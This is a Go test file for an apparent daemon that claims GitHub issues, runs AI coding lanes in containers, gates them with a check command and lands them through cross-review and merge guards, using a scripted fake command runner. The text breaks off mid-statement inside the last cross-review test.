package runner

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/azusachino/uta/internal/policy"
	"github.com/azusachino/uta/internal/sys"
	"github.com/azusachino/uta/internal/workstation"
)

// rule answers one command. The first matching rule wins, so a command that
// legitimately repeats (a replayed replay, a re-read claim) needs only one entry.
type rule struct {
	match    func(string) bool
	out      string
	err      error
	timedOut bool
}

// scripted is a FakeRunner that answers only what a test declared, and records
// every command so a test can assert what the daemon did and did not run.
type scripted struct {
	r     *sys.FakeRunner
	calls []string
	rules []rule
}

func newScripted() *scripted {
	s := &scripted{r: &sys.FakeRunner{}}
	s.r.Handler = func(_ context.Context, cmd sys.Cmd) (sys.Result, error) {
		key := cmd.Name + " " + strings.Join(cmd.Args, " ")
		s.calls = append(s.calls, key)
		for _, r := range s.rules {
			if r.match(key) {
				return sys.Result{Stdout: r.out, TimedOut: r.timedOut}, r.err
			}
		}
		return sys.Result{}, fmt.Errorf("unexpected command: %s", key)
	}
	return s
}

// exact answers one command line verbatim.
func (s *scripted) exact(key, out string) *scripted {
	s.rules = append(s.rules, rule{match: func(k string) bool { return k == key }, out: out})
	return s
}

// contains answers the first command whose line holds fragment.
func (s *scripted) contains(fragment, out string) *scripted {
	s.rules = append(s.rules, rule{match: func(k string) bool { return strings.Contains(k, fragment) }, out: out})
	return s
}

// containsErr answers with an error, as a refused command does.
func (s *scripted) containsErr(fragment string, out string, err error) *scripted {
	s.rules = append(s.rules, rule{match: func(k string) bool { return strings.Contains(k, fragment) }, out: out, err: err})
	return s
}

// front answers a command before any earlier rule, so a later tick can change
// what a command that repeats (a re-read claim) returns.
func (s *scripted) front(fragment, out string) *scripted {
	added := rule{match: func(k string) bool { return strings.Contains(k, fragment) }, out: out}
	s.rules = append([]rule{added}, s.rules...)
	return s
}

// frontErr answers a command before any earlier rule, with an error, so a test
// can make one later command of an otherwise scripted flow fail.
func (s *scripted) frontErr(fragment, out string, err error) *scripted {
	added := rule{match: func(k string) bool { return strings.Contains(k, fragment) }, out: out, err: err}
	s.rules = append([]rule{added}, s.rules...)
	return s
}

// frontTimeout answers a command before any earlier rule as the runner reports a
// process its own ceiling killed: partial output, TimedOut set, and an error.
func (s *scripted) frontTimeout(fragment, out string) *scripted {
	added := rule{match: func(k string) bool { return strings.Contains(k, fragment) }, out: out,
		err: &sys.ExitError{ExitCode: -1}, timedOut: true}
	s.rules = append([]rule{added}, s.rules...)
	return s
}

// ran reports whether any command line started with prefix.
func (s *scripted) ran(prefix string) bool {
	for _, call := range s.calls {
		if strings.HasPrefix(call, prefix) {
			return true
		}
	}
	return false
}

// count counts the commands whose line holds fragment.
func (s *scripted) count(fragment string) int {
	n := 0
	for _, call := range s.calls {
		if strings.Contains(call, fragment) {
			n++
		}
	}
	return n
}

const (
	testRepo   = "alpha"
	testSlug   = "azusachino/alpha"
	testURL    = "git@github.com:azusachino/alpha.git"
	testIssue  = 42
	testEvent  = "101"
	testBranch = "auto/issue-42-101"
	testSHA    = "0123456789abcdef0123456789abcdef01234567"
)

// harness is one daemon wired to a scripted command runner and temp directories.
type harness struct {
	t        *testing.T
	d        *Daemon
	script   *scripted
	stateDir string
	mirror   string
	runID    string
	runDir   string
	work     string
	hostRepo string
	bundle   string
	warmup   string
	gate     string
	cfgPath  string
	platPath string
}

func newHarness(t *testing.T) *harness {
	t.Helper()
	stateDir := t.TempDir()
	cfg := testConfig()
	cfg.MirrorDir = filepath.Join(t.TempDir(), "mirrors")
	cfg.CacheDir = filepath.Join(t.TempDir(), "cache")
	cfg.Repos[testRepo] = policy.RepoPolicy{Enabled: true, GateCmd: "make check"}
	cfg.Roles = map[string]policy.Role{
		RoleWriter: {Routes: []policy.Route{route("pi", "gateway/deepseek-v4", "deepseek")}},
		RoleFixer:  {Routes: []policy.Route{route("pi", "gateway/glm-5", "glm")}},
	}

	catalog := &workstation.Catalog{Repos: map[string]workstation.Repo{
		testRepo: {Name: testRepo, URL: testURL, Branch: "main", Class: "personal"},
	}}

	s := newScripted()
	d := NewDaemon(cfg, catalog, s.r, stateDir)
	d.Now = func() time.Time { return base }
	d.Nonce = func() string { return "" }
	d.UtaBinary = "uta"
	d.ConfigPath = "/cfg/runner.toml"
	d.PlatformPath = "/cfg/platform.toml"

	runID := RunID(testRepo, testIssue, testEvent)
	runDir := filepath.Join(stateDir, "runs", runID)
	return &harness{
		t:        t,
		d:        d,
		script:   s,
		stateDir: stateDir,
		mirror:   filepath.Join(cfg.MirrorDir, testRepo+".git"),
		runID:    runID,
		runDir:   runDir,
		work:     filepath.Join(runDir, "work", testRepo),
		hostRepo: filepath.Join(runDir, "host-repo", testRepo),
		bundle:   filepath.Join(runDir, "bundle"),
		warmup:   filepath.Join(runDir, "warmup"),
		gate:     filepath.Join(runDir, "gate"),
		cfgPath:  "/cfg/runner.toml",
		platPath: "/cfg/platform.toml",
	}
}

func (h *harness) journal() string { return JournalPath(h.stateDir, h.runID) }

// flags is the --config/--platform suffix every uta verb carries.
func (h *harness) flags() string {
	return "--config " + h.cfgPath + " --platform " + h.platPath
}

// laneOutput is one clean pi lane stream.
func laneOutput(tokens int64) string {
	return strings.Join([]string{
		piSessionHeader,
		assistantMessage("stop", "", tokens, `[{"type":"text","text":"done"}]`),
	}, "\n")
}

// pollTheIssue scripts the read side of a poll: one eligible issue, started by the
// owner, and the claim write.
func (h *harness) pollTheIssue() {
	h.script.exact("gh issue list --repo "+testSlug+" --state open --limit 200 --json number,title,body,author,labels,state",
		mustJSON(h.t, []any{issue(testIssue, testActor, StartActorType, LabelRun)}))
	h.script.exact(fmt.Sprintf("gh api --paginate repos/%s/issues/%d/timeline", testSlug, testIssue),
		mustJSON(h.t, []any{labeled(101, LabelRun, testActor, StartActorType)}))
	h.script.exact(fmt.Sprintf("gh issue view %d --repo %s --json state,labels", testIssue, testSlug),
		mustJSON(h.t, map[string]any{"state": "OPEN", "labels": []any{map[string]any{"name": LabelRunning}}}))
	h.script.exact(fmt.Sprintf("gh issue edit %d --repo %s --add-label running", testIssue, testSlug), "")
}

// laneMachinery scripts the git and podman work of one lane: the mirror, the
// runner's own copy, the lane clone, the warmup copy and the container.
func (h *harness) laneMachinery(piOutput string) {
	h.script.exact("git clone --mirror "+testURL+" "+h.mirror, "")
	h.script.exact("git -C "+h.mirror+" fetch --prune", "")
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.hostRepo, "")
	h.script.exact("git -C "+h.hostRepo+" remote set-url origin "+testURL, "")
	h.script.exact("git -C "+h.hostRepo+" fetch --prune "+h.mirror+" +refs/heads/main:refs/remotes/origin/main", "")
	h.script.containsErr("git -C "+h.hostRepo+" rev-parse --verify --quiet refs/heads/"+testBranch, "", &sys.ExitError{ExitCode: 1})
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.work, "")
	h.script.exact("git -C "+h.work+" checkout -B "+testBranch+" origin/main", "")
	h.script.exact("git -C "+h.work+" remote set-url origin "+h.mirror, "")
	h.script.exact("git clone --no-hardlinks --branch main "+h.mirror+" "+h.warmup, "")
	h.script.contains("sh -c mise install", "")
	h.script.contains("pi -p --no-session", piOutput)
	h.bundleMachinery()
}

// bundleMachinery scripts the container-side export and the fetch that carries
// its bundle into the runner's own copy.
func (h *harness) bundleMachinery() {
	h.script.contains("uta-"+h.runID+"-bundle", "")
	h.script.exact("git -C "+h.hostRepo+" fetch "+filepath.Join(h.bundle, bundleFile)+" +HEAD:"+laneStagingRef, "")
	h.script.exact("git -C "+h.hostRepo+" checkout -B "+testBranch+" "+laneStagingRef, "")
}

// commits scripts the count of commits the lane branch is ahead of origin/main.
func (h *harness) commits(count string) {
	h.script.exact("git -C "+h.hostRepo+" rev-list --count origin/main..HEAD", count+"\n")
}

// gateMachinery scripts one passing independent gate.
func (h *harness) gateMachinery() {
	h.script.exact("git -C "+h.hostRepo+" rev-parse HEAD", testSHA+"\n")
	h.script.exact("git clone --no-hardlinks "+h.hostRepo+" "+h.gate, "")
	h.script.exact("git -C "+h.gate+" checkout --detach "+testSHA, "")
	h.script.contains("sh -c make check", "")
	h.script.exact("git -C "+h.gate+" status --porcelain", "")
}

// landMachinery scripts the boundary verbs of one successful landing.
func (h *harness) landMachinery() {
	h.script.exact("git -C "+h.hostRepo+" rev-parse HEAD", testSHA+"\n")
	h.script.contains("git diff --no-renames --name-only -z origin/main.."+testSHA, "internal/x.go\x00")
	h.script.exact("uta git push --repo "+h.hostRepo+" --branch "+testBranch+" --base main --json "+h.flags(), `{"pushed":true}`)
	h.script.contains("uta pr open", `{"created":true,"number":7,"url":"https://github.com/azusachino/alpha/pull/7"}`)
	h.script.contains("uta pr merge", `{"merged":true}`)
	h.script.exact(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label done", testIssue, testSlug), "")
	h.script.contains(fmt.Sprintf("gh issue comment %d", testIssue), "")
}

// step runs one tick at the harness's fixed clock.
func (h *harness) step(opts StepOptions) StepReport {
	h.t.Helper()
	if opts.Now.IsZero() {
		opts.Now = base
	}
	report, err := h.d.StepOnce(context.Background(), opts)
	if err != nil {
		h.t.Fatalf("step: %v", err)
	}
	return report
}

func TestStepOnceClaimsLaneGateAndLands(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	h.laneMachinery(laneOutput(2170))
	h.commits("1")
	h.gateMachinery()
	h.landMachinery()
	// Every reconcile removes the container a crash could have left behind.
	h.script.contains("podman rm -f --ignore", "")

	first := h.step(StepOptions{})
	if len(first.Claims) != 1 || !first.Claims[0].Claimed {
		t.Fatalf("claims = %+v, want one claimed issue", first.Claims)
	}
	if first.Claims[0].Tier != policy.TierGateOnly {
		t.Fatalf("tier = %q, want gate-only", first.Claims[0].Tier)
	}
	if len(first.Runs) != 1 || first.Runs[0].Acted != ActionRunLane {
		t.Fatalf("runs = %+v, want one writer lane", first.Runs)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepRunGate || state.TokensUsed != 2170 {
		t.Fatalf("state = step %q tokens %d, want run_gate and 2170", state.Step, state.TokensUsed)
	}
	if state.IssueTitle == "" || state.EventID != testEvent {
		t.Fatalf("state = %+v, want the issue snapshot and event id", state)
	}

	second := h.step(StepOptions{})
	if len(second.Runs) != 1 || second.Runs[0].Acted != ActionRunGate {
		t.Fatalf("runs = %+v, want the gate", second.Runs)
	}
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.GateVerdict != GatePass || state.Tier != policy.TierGateOnly {
		t.Fatalf("gate = %q tier = %q, want pass at gate-only", state.GateVerdict, state.Tier)
	}

	third := h.step(StepOptions{})
	if len(third.Runs) != 1 || third.Runs[0].Acted != ActionLand {
		t.Fatalf("runs = %+v, want the landing", third.Runs)
	}
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusMerged || state.PRNumber != 7 {
		t.Fatalf("state = %+v, want a merged run with PR 7", state)
	}

	fourth := h.step(StepOptions{})
	if len(fourth.Runs) != 1 || fourth.Runs[0].Status != StatusMerged || fourth.Runs[0].Next != ActionDone {
		t.Fatalf("runs = %+v, want a finished run", fourth.Runs)
	}

	// The lane only committed: no push, PR or merge happened before the gate.
	if got := h.script.count("uta git push --repo " + h.hostRepo); got != 1 {
		t.Fatalf("uta git push calls = %d, want exactly one", got)
	}
	gateAt := -1
	for i, call := range h.script.calls {
		if strings.Contains(call, "sh -c make check") {
			gateAt = i
			break
		}
	}
	if gateAt < 0 {
		t.Fatalf("calls = %v, want a gate run", h.script.calls)
	}
	for _, call := range h.script.calls[:gateAt] {
		if strings.HasPrefix(call, "uta ") {
			t.Fatalf("a boundary verb ran before the gate: %s", call)
		}
	}
}

func TestStepOnceDryRunPlansAndWritesNothing(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()

	report := h.step(StepOptions{DryRun: true})
	if !report.DryRun {
		t.Fatal("report must say it was a dry run")
	}
	if len(report.Claims) != 1 || report.Claims[0].Claimed {
		t.Fatalf("claims = %+v, want one planned and unclaimed", report.Claims)
	}
	if report.Claims[0].Reason == "" {
		t.Fatal("a dry-run claim must say why nothing happened")
	}
	if _, err := os.Stat(h.journal()); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("a dry run must not write a journal: %v", err)
	}
	for _, forbidden := range []string{"gh issue edit", "git clone", "podman run", "uta "} {
		if h.script.ran(forbidden) {
			t.Fatalf("a dry run must not run %q", forbidden)
		}
	}
}

func TestReconcileRemovesTheOrphanBeforeResuming(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	// A crash between lane_started and lane_done leaves a container behind.
	for _, ev := range []Event{
		func() Event {
			ev := NewEvent(KindClaimed, base)
			ev.RunID, ev.Repo, ev.Issue, ev.EventID = h.runID, testRepo, testIssue, testEvent
			ev.Tier = policy.TierGateOnly
			ev.IssueTitle = "Issue 42"
			return ev
		}(),
		func() Event {
			ev := laneStarted(time.Minute, RoleWriter, 0)
			ev.RunID, ev.Repo, ev.Issue = h.runID, testRepo, testIssue
			ev.Container = ContainerName(h.runID, RoleWriter)
			ev.Cidfile = filepath.Join(h.runDir, laneCidFile)
			return ev
		}(),
	} {
		if err := os.MkdirAll(h.runDir, dirPerm); err != nil {
			t.Fatal(err)
		}
		if err := Append(h.journal(), ev); err != nil {
			t.Fatalf("append %s: %v", ev.Kind, err)
		}
	}
	cidfile := filepath.Join(h.runDir, laneCidFile)
	if err := os.WriteFile(cidfile, []byte("deadbeef\n"), filePerm); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(h.mirror, dirPerm); err != nil {
		t.Fatal(err)
	}

	h.script.contains("podman rm -f --ignore", "")
	h.script.exact(fmt.Sprintf("gh issue view %d --repo %s --json state,labels", testIssue, testSlug),
		mustJSON(t, map[string]any{"state": "OPEN", "labels": []any{map[string]any{"name": LabelRunning}}}))
	h.script.exact("git -C "+h.mirror+" fetch --prune", "")
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.hostRepo, "")
	h.script.exact("git -C "+h.hostRepo+" remote set-url origin "+testURL, "")
	h.script.exact("git -C "+h.hostRepo+" fetch --prune "+h.mirror+" +refs/heads/main:refs/remotes/origin/main", "")
	h.script.containsErr("git -C "+h.hostRepo+" rev-parse --verify --quiet refs/heads/"+testBranch, "", &sys.ExitError{ExitCode: 1})
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.work, "")
	h.script.exact("git -C "+h.work+" checkout -B "+testBranch+" origin/main", "")
	h.script.exact("git -C "+h.work+" remote set-url origin "+h.mirror, "")
	h.script.exact("git clone --no-hardlinks --branch main "+h.mirror+" "+h.warmup, "")
	h.script.contains("sh -c mise install", "")
	h.script.contains("pi -p --no-session", laneOutput(900))
	h.bundleMachinery()
	h.commits("1")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionRunLane {
		t.Fatalf("runs = %+v, want the lane to resume", report.Runs)
	}
	want := "podman rm -f --ignore " + ContainerName(h.runID, RoleWriter) + " deadbeef"
	if !h.script.ran(want) {
		t.Fatalf("calls = %v\nwant %q first", h.script.calls, want)
	}
	if _, err := os.Stat(cidfile); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("the stale cidfile must be removed: %v", err)
	}
	// The mirror already existed, so no mirror clone is repeated.
	if h.script.ran("git clone --mirror") {
		t.Fatal("an existing mirror must not be cloned again")
	}
}

func TestAggregateDailySumsTheDay(t *testing.T) {
	stateDir := t.TempDir()
	writeRun := func(repo, event string, start time.Time, tokens int64) {
		t.Helper()
		runID := RunID(repo, testIssue, event)
		journal := JournalPath(stateDir, runID)
		if err := os.MkdirAll(filepath.Dir(journal), dirPerm); err != nil {
			t.Fatal(err)
		}
		claimed := NewEvent(KindClaimed, start)
		claimed.RunID, claimed.Repo, claimed.Issue, claimed.EventID = runID, repo, testIssue, event
		claimed.Tier = policy.TierGateOnly
		claimed.IssueTitle = "Issue 42"
		done := NewEvent(KindLaneDone, start.Add(time.Minute))
		done.Tokens = tokens
		for _, ev := range []Event{claimed, done} {
			if err := Append(journal, ev); err != nil {
				t.Fatalf("append: %v", err)
			}
		}
	}
	writeRun("alpha", "1", base, 1000)
	writeRun("acme", "2", base.Add(2*time.Hour), 500)
	writeRun("alpha", "3", base.Add(-24*time.Hour), 4000)

	totals, err := AggregateDaily(stateDir, base)
	if err != nil {
		t.Fatalf("aggregate: %v", err)
	}
	if totals.Runs != 2 || totals.Tokens != 1500 {
		t.Fatalf("totals = %+v, want 2 runs and 1500 tokens", totals)
	}

	jst := time.FixedZone("JST", 9*60*60)
	totals, err = AggregateDaily(stateDir, base.In(jst))
	if err != nil {
		t.Fatalf("aggregate: %v", err)
	}
	if totals.Runs != 2 || totals.Tokens != 1500 {
		t.Fatalf("JST totals = %+v, want the same two runs (10:00Z and 12:00Z are the same day)", totals)
	}
}

func TestGateWithoutAGateCommandStops(t *testing.T) {
	h := newHarness(t)
	h.d.Config.Repos[testRepo] = policy.RepoPolicy{Enabled: true}
	h.claimAndLane(t)

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "gate_cmd") {
		t.Fatalf("reason = %q, want it to name the missing gate_cmd", report.Runs[0].Reason)
	}
	if h.script.count("make check") != 0 {
		t.Fatal("nothing may run when the repo defines no gate")
	}
}

// claimAndLane drives a fresh harness through a claim and one lane, so a test can
// start from the gate step.
func (h *harness) claimAndLane(t *testing.T) {
	t.Helper()
	h.pollTheIssue()
	h.laneMachinery(laneOutput(100))
	h.commits("1")
	h.script.contains("podman rm -f --ignore", "")
	h.step(StepOptions{})
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepRunGate {
		t.Fatalf("step = %q, want run_gate", state.Step)
	}
}

func TestLaneRateLimitCoolsTheRoute(t *testing.T) {
	h := newHarness(t)
	h.d.Config.Roles[RoleWriter] = policy.Role{Routes: []policy.Route{
		route("pi", "gateway/deepseek-v4", "deepseek"),
		route("pi", "gateway/glm-5", "glm"),
	}}
	limited := strings.Join([]string{piSessionHeader, assistantMessage("error", "429 rate limit", 300, "[]")}, "\n")
	h.pollTheIssue()
	h.script.exact("git clone --mirror "+testURL+" "+h.mirror, "")
	h.script.exact("git -C "+h.mirror+" fetch --prune", "")
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.hostRepo, "")
	h.script.exact("git -C "+h.hostRepo+" remote set-url origin "+testURL, "")
	h.script.exact("git -C "+h.hostRepo+" fetch --prune "+h.mirror+" +refs/heads/main:refs/remotes/origin/main", "")
	h.script.containsErr("git -C "+h.hostRepo+" rev-parse --verify --quiet refs/heads/"+testBranch, "", &sys.ExitError{ExitCode: 1})
	h.script.exact("git clone --no-hardlinks "+h.mirror+" "+h.work, "")
	h.script.exact("git -C "+h.work+" checkout -B "+testBranch+" origin/main", "")
	h.script.exact("git -C "+h.work+" remote set-url origin "+h.mirror, "")
	h.script.exact("git clone --no-hardlinks --branch main "+h.mirror+" "+h.warmup, "")
	h.script.contains("sh -c mise install", "")
	h.script.contains("--model gateway/deepseek-v4", limited)
	h.script.contains("--model gateway/glm-5", laneOutput(50))
	h.bundleMachinery()
	h.commits("1")
	h.script.contains("podman rm -f --ignore", "")

	h.step(StepOptions{})
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status == StatusPaused {
		t.Fatalf("state = %+v, want to carry on with the next route", state)
	}
	if _, ok := state.Cooldowns[RouteKey("pi", "gateway/deepseek-v4")]; !ok {
		t.Fatalf("cooldowns = %v, want the limited route recorded", state.Cooldowns)
	}
	if state.TokensUsed != 300 {
		t.Fatalf("tokens = %d, want the rate-limited attempt's 300 counted", state.TokensUsed)
	}
	if state.Step != StepRunLane {
		t.Fatalf("step = %q, want the run to stay on the lane after a rate limit", state.Step)
	}

	h.step(StepOptions{})
	state, err = Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepRunGate {
		t.Fatalf("step = %q, want run_gate after the second route worked", state.Step)
	}
	if !h.script.ran("podman run") || !strings.Contains(strings.Join(h.script.calls, "\n"), "gateway/glm-5") {
		t.Fatalf("calls = %v, want the second route to take the lane", h.script.calls)
	}
	if h.script.count("--model gateway/deepseek-v4") != 1 {
		t.Fatal("a cooling route must not be used twice")
	}
}

func TestLaneWithoutACommitStops(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	h.laneMachinery(laneOutput(10))
	// The export container still hands over the bundle, but it reports that the
	// lane left uncommitted work behind.
	h.script.frontErr("uta-"+h.runID+"-bundle", "", &sys.ExitError{ExitCode: dirtyExit, Stderr: dirtyMarker})
	h.commits("0")
	h.script.contains("podman rm -f --ignore", "")
	h.script.contains(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label blocked", testIssue, testSlug), "")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "dirty") {
		t.Fatalf("reason = %q, want it to name the dirty worktree", report.Runs[0].Reason)
	}
	if h.script.ran("uta git push") {
		t.Fatal("nothing may be pushed without a commit")
	}
}

// A lane that made no commit keeps its explanation on the host. The stop reason is
// posted to GitHub, so it names pi's stop reason and never the reply.
func TestLaneWithoutACommitKeepsItsReply(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	const reply = "the issue names a file that does not exist"
	h.laneMachinery(strings.Join([]string{piSessionHeader, assistantMessage("length", "", 10, `[{"type":"text","text":"`+reply+`"}]`)}, "\n"))
	h.commits("0")
	h.script.contains(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label blocked", testIssue, testSlug), "")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || !strings.Contains(report.Runs[0].Reason, `pi stop reason "length"`) {
		t.Fatalf("runs = %+v, want the stop reason named", report.Runs)
	}
	if strings.Contains(report.Runs[0].Reason, reply) {
		t.Fatalf("reason = %q, want the reply kept off GitHub", report.Runs[0].Reason)
	}
	path := filepath.Join(h.runDir, laneReplyFile)
	data, err := os.ReadFile(path)
	if err != nil || strings.TrimSpace(string(data)) != reply {
		t.Fatalf("reply = %q, %v, want %q", data, err, reply)
	}
	if info, err := os.Stat(path); err != nil || info.Mode().Perm() != laneReplyPerm {
		t.Fatalf("mode = %v, %v, want %o", info, err, laneReplyPerm)
	}
}

func TestLaneTimeoutStopsWithItsOwnReason(t *testing.T) {
	h := newHarness(t)
	h.pollTheIssue()
	h.laneMachinery(laneOutput(10))
	h.script.frontTimeout("pi -p --no-session", laneOutput(10))
	h.commits("0")
	h.script.contains("podman rm -f --ignore", "")
	h.script.contains(fmt.Sprintf("gh issue edit %d --repo %s --remove-label running --add-label blocked", testIssue, testSlug), "")

	report := h.step(StepOptions{})
	want := "the writer lane timed out after " + time.Duration(h.d.Config.LaneTimeout).String()
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if report.Runs[0].Reason != want {
		t.Fatalf("reason = %q, want %q", report.Runs[0].Reason, want)
	}
}

func TestMaxConcurrentBlocksClaims(t *testing.T) {
	h := newHarness(t)
	h.d.Config.MaxConcurrent = 1
	h.claimAndLane(t)

	report := h.step(StepOptions{DryRun: true})
	if len(report.Claims) != 1 || report.Claims[0].Reason == "" {
		t.Fatalf("claims = %+v, want the bound explained", report.Claims)
	}
	if !strings.Contains(report.Claims[0].Reason, "max_concurrent") {
		t.Fatalf("reason = %q, want max_concurrent", report.Claims[0].Reason)
	}
	if h.script.count("gh issue list") != 1 {
		t.Fatal("a repo whose slot is taken must not be polled again")
	}
}

func TestLandRefusalIsTheOwnersPacket(t *testing.T) {
	h := newHarness(t)
	h.claimAndLane(t)
	h.gateMachinery()
	h.step(StepOptions{})

	h.script.contains("podman rm -f --ignore", "")
	h.script.exact("git -C "+h.hostRepo+" rev-list --count origin/main..HEAD", "1\n")
	h.script.exact("git -C "+h.hostRepo+" rev-parse HEAD", testSHA+"\n")
	h.script.contains("git diff --no-renames --name-only -z", "Makefile\x00")
	h.script.contains("uta git push", `{"pushed":true}`)
	h.script.contains("uta pr open", `{"created":true,"number":9,"url":"https://github.com/azusachino/alpha/pull/9"}`)
	h.script.containsErr("uta pr merge", `{"verdict":"ask","rule":"protected-path","reason":"a changed path matches the protected pattern **/Makefile"}`, &sys.ExitError{ExitCode: 3})
	h.script.contains("gh issue edit", "")
	h.script.contains("gh issue comment", "")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionLand {
		t.Fatalf("runs = %+v, want the landing to run", report.Runs)
	}
	if !strings.Contains(report.Runs[0].Reason, "needs you") {
		t.Fatalf("reason = %q, want the owner packet", report.Runs[0].Reason)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Status != StatusStopped {
		t.Fatalf("status = %q, want stopped with the owner's packet", state.Status)
	}
}

func TestCrossReviewStopsForTheReviewer(t *testing.T) {
	h := newHarness(t)
	h.d.Config.Repos[testRepo] = policy.RepoPolicy{Enabled: true, GateCmd: "make check", ReviewTier: policy.TierCrossReview}
	h.claimAndLane(t)
	h.gateMachinery()
	h.step(StepOptions{})
	h.script.contains("podman rm -f --ignore", "")
	h.script.contains("gh issue edit", "")
	h.script.contains("gh issue comment", "")

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Status != StatusBlocked {
		t.Fatalf("runs = %+v, want a blocked stop", report.Runs)
	}
	if h.script.ran("uta git push") {
		t.Fatal("an unreviewed cross-review run must not push")
	}
}

// reviewerRoutes gives the reviewer role the routes a test needs. A reviewer only
// answers on a family the run has not used, so tests pick one apart from the
// writer's.
func (h *harness) reviewerRoutes(routes ...policy.Route) {
	h.d.Config.Roles[RoleReviewer] = policy.Role{Routes: routes}
}

// reviewOutput is one pi reviewer stream whose final assistant text is a verdict.
func reviewOutput(verdict, summary string) string {
	answer, err := json.Marshal(map[string]string{"verdict": verdict, "summary": summary})
	if err != nil {
		panic(err)
	}
	content, err := json.Marshal([]map[string]string{{"type": "text", "text": string(answer)}})
	if err != nil {
		panic(err)
	}
	return strings.Join([]string{piSessionHeader, assistantMessage("stop", "", 88, string(content))}, "\n")
}

// crossReviewGate drives a cross-review harness through the claim, the lane and the
// gate, so a test can start from the review step.
func (h *harness) crossReviewGate(t *testing.T) {
	t.Helper()
	h.d.Config.Repos[testRepo] = policy.RepoPolicy{Enabled: true, GateCmd: "make check", ReviewTier: policy.TierCrossReview}
	h.claimAndLane(t)
	h.gateMachinery()
	h.step(StepOptions{})
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Step != StepRunReview {
		t.Fatalf("step = %q, want run_review after a green gate", state.Step)
	}
}

// reviewMachinery scripts the snapshot the reviewer reads.
func (h *harness) reviewMachinery() {
	h.script.exact("git -C "+h.hostRepo+" diff origin/main..HEAD",
		"diff --git a/internal/x.go b/internal/x.go\n+// changed\n")
}

// verdict reads <run_dir>/verdict.json as the merge guard does.
func (h *harness) verdict(t *testing.T) verdictDoc {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(h.runDir, verdictFile))
	if err != nil {
		t.Fatalf("read verdict: %v", err)
	}
	var doc verdictDoc
	if err := json.Unmarshal(data, &doc); err != nil {
		t.Fatalf("verdict json: %v", err)
	}
	return doc
}

func TestCrossReviewApprovalLandsWithTheVerdictFile(t *testing.T) {
	h := newHarness(t)
	h.reviewerRoutes(route("pi", "gateway/qwen-review", "qwen"))
	h.script.contains("--model gateway/qwen-review", reviewOutput("pass", "the diff does what the issue asks"))
	h.reviewMachinery()
	h.crossReviewGate(t)

	report := h.step(StepOptions{})
	if len(report.Runs) != 1 || report.Runs[0].Acted != ActionRunReview {
		t.Fatalf("runs = %+v, want the reviewer to run", report.Runs)
	}
	state, err := Replay(h.journal())
	if err != nil {
		t.Fatalf("replay: %v", err)
	}
	if state.Verdict != VerdictApprove {
		t.Fatalf("verdict = %q, want %q", state.Verdict, VerdictApprove)
	}
	if state.Step != StepLand {
		t.Fatalf("step = %q, want land after an approving review", state.Step)
	}
	if state.TokensUsed != 188 {
		t.Fatalf("tokens = %d, want the writer's 100 plus the reviewer's 88", state.TokensUsed)
	}

	doc := h.verdict(t)
	if doc.Verdict != VerdictApprove || doc.HeadSHA != testSHA || doc.ReviewerFamily != "qwen" {
		t.Fatalf("verdict file = %+v, want APPROVE at %s from qwen", doc, testSHA)
	}
	if len(doc.FamiliesUsed) != 1 || doc.FamiliesUsed[0] != "deepseek" {
		t.Fatalf("families_used = %v, want only the writer's family", doc.FamiliesUsed)
	}

	// The bundle holds exactly what the reviewer may read, and the reviewer ran
	// in a read-only container over it, never over the lane checkout.
	for _, name := range []string{diffFile, issueFile, gateLogFile} {
		if _, err := os.Stat(filepath.Join(h.runDir, reviewSubdir, name)); err != nil {
			t.Fatalf("review bundle is missing %s: %v", name, err)
		}
	}
	bundle := filepath.Join(h.runDir, reviewSubdir)
	reviewCall := ""
	for _, call := range h.script.calls {
		if strings.Contains(call, "uta-"+h.runID+"-review") {
			reviewCall = call
		}
	}
	if reviewCall == "" {
		t.Fatalf("calls = %v, want one review container", h.script.calls)
	}
	for _, want := range []string{
		"-v " + bundle + ":/workspace:ro",
		"-e " + policy.DefaultGatewayKeyEnv,
		"--model gateway/qwen-review",
